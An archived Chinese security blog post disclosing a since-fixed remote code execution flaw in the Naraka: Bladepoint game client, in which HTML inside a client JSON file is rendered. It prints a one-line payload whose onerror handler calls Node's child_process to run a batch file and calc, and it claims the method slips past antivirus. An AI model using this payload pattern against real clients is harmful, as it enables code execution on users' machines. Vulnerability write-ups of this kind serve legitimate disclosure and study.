---
title: 【漏洞已修复】永劫无间客户端RCE漏洞
author: 535yx
blog_name: YX'BLOG - 分享信安知识
blog_url: https://535yx.cn/
source_url: https://535yx.cn/index.php/archives/1339
published_at: '2023-11-09'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- rce
- 永劫无间
- 客户端
- 权限提升
- 命令执行
summary: 0x00前言相信大家之前都看过我博客这篇添加了密码。距离发现这个漏洞已经一年多了，这个漏洞现在已经修复了遂把他公开出来给大家学习一下。其实蛮简单的~~~（PS：本文单纯讲漏洞。不涉及实战利用）0...
license: 版权归原作者所有
content_hash: sha256:9fcb8a8acc8558c65eb4ef1814e7a1ceabd858eb32691f0f8215dea7b50b1e6c
---

> **原文标题**：【漏洞已修复】永劫无间客户端RCE漏洞
> **作者 / 博客**：535yx（[YX'BLOG - 分享信安知识](https://535yx.cn/)）
> **原文链接**：<https://535yx.cn/index.php/archives/1339>
> **发布日期**：2023-11-09 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 0x00前言

相信大家之前都看过我博客这篇添加了密码。距离发现这个漏洞已经一年多了，
这个漏洞现在已经修复了遂把他公开出来给大家学习一下。其实蛮简单的~~~
（PS：本文单纯讲漏洞。不涉及实战利用）

# 0x01 正文

该漏洞产生文件在这个路径

![35990-xzpaa7tg7gp.png](./images/01.webp)

![09872-2mo4nun0l54.png](./images/02.webp)

该json文件中有调用到html代码的应该都可以触发该漏洞。这里我用上图这个地方来演示。

```
<audio src=x onerror=require('child_process').exec('1.bat');><audio src=x onerror=require('child_process').exec('calc');>
```

先建个低权限用户(实际上一个bat就足够咯。我为了展示效果就先手动加一下了)

![16116-z191u79gkn.png](./images/03.webp)

建一个bat文件

![28062-s1pgndgrzti.png](./images/04.webp)

![65700-f8ub2yqiooh.png](./images/05.webp)

点击这个地方就能触发了(真实情况下不会只能点击这里。Json里还有更新之类的地方可以自动触发的！我是就拿了这个来演示)

![65405-3bj7fw3w0k4.png](./images/06.webp)

![43525-uvpnofhpl2.png](./images/07.webp)

而且利用该漏洞还能完美的绕过了火绒等杀软的拦截(其实就跟白进程+黑dll意思差不多)。我把视频放在了百度网盘里
链接: <https://pan.baidu.com/s/131L8BlRS_nzDUVniethORg?pwd=fukg> 提取码: fukg 复制这段内容后打开百度网盘手机App，操作更方便哦
--来自百度网盘超级会员v4的分享

# 0x02 附上截图

(PS:tmd,拍视频时候手快把原用户给删了，当时我人直接麻咯)

![40042-l5wddn0tfej.png](./images/08.webp)
